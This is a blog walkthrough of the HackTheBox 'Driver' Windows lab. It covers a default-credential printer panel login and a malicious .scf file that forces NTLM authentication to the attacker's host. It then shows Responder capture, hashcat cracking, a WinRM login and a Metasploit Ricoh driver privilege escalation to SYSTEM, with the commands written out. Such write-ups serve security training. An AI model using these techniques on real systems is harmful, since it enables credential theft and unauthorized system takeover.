---
title: "Hackthebox Driver Walkthrough"
description: "Hackthebox Driver Walkthrough"
date: 2026-12-18 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Driver,Walkthrough,Windows]
image :
    path : /assets/img/driver/banner.png
---

- Driver is a Windows Easy Level Machine . i log into a printer firmware panel with default creds , upload a malicious .scf file to the firmware share that forces the box to authenticate to my responder , crack tony's NetNTLMv2 hash , winrm in , and then abuse the vulnerable Ricoh printer driver to escalate to SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . port 80 asks for basic auth to an MFP firmware update center , and admin:admin just works .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/driver]
└─$ whatweb http://10.129.14.98/
http://10.129.14.98/ [401 Unauthorized] Microsoft-IIS[10.0], WWW-Authenticate[MFP Firmware Update Center. Please enter password for admin][Basic]
```

![](/assets/img/driver/20260612105552.png)

![](/assets/img/driver/20260612105752.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the firmware update page lets me select a printer model and upload a file to a share . instead of real firmware i dropped a windows shell command file ( .scf ) that points its icon at a UNC path on my box . when a user or process browses the share , it tries to authenticate to me .

```
[Shell]
Command=2
IconFile=\\10.10.16.63\share\nothing.ico
[Taskbar]
Command=ToggleDesktop
```

![](/assets/img/driver/20260612112627.png)

- with responder running i captured tony's NetNTLMv2 hash and cracked it with hashcat .

```
┌──(kali㉿kali)-[~]
└─$ sudo responder -I tun0
[SMB] NTLMv2-SSP Username : DRIVER\tony
[SMB] NTLMv2-SSP Hash     : tony::DRIVER:4ef4182e5e23e2e1:...
```

```
┌──(kali㉿kali)-[~]
└─$ hashcat -m 5600 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
TONY::DRIVER:...:liltony
```

- tony is in the remote management users so i logged in over winrm and grabbed the user flag .

```
┌──(kali㉿kali)-[~]
└─$ evil-winrm -i 10.129.14.98 -u tony -p liltony
*Evil-WinRM* PS C:\Users\tony\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the powershell history gave away the hint , an Add-Printer command for a RICOH PCL6 driver . that driver is affected by a known local privilege escalation , so i brought in a meterpreter session and ran the ricoh_driver_privesc module .

```
*Evil-WinRM* PS C:\Users\tony> type C:\Users\tony\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
Add-Printer -PrinterName "RICOH_PCL6" -DriverName 'RICOH PCL6 UniversalDriver V4.23' -PortName 'lpt1:'
```

```
msf exploit(windows/local/ricoh_driver_privesc) > exploit
[+] The target appears to be vulnerable. Ricoh driver directory has full permissions
[*] Meterpreter session 2 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

```
C:\Users\Administrator\Desktop>type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
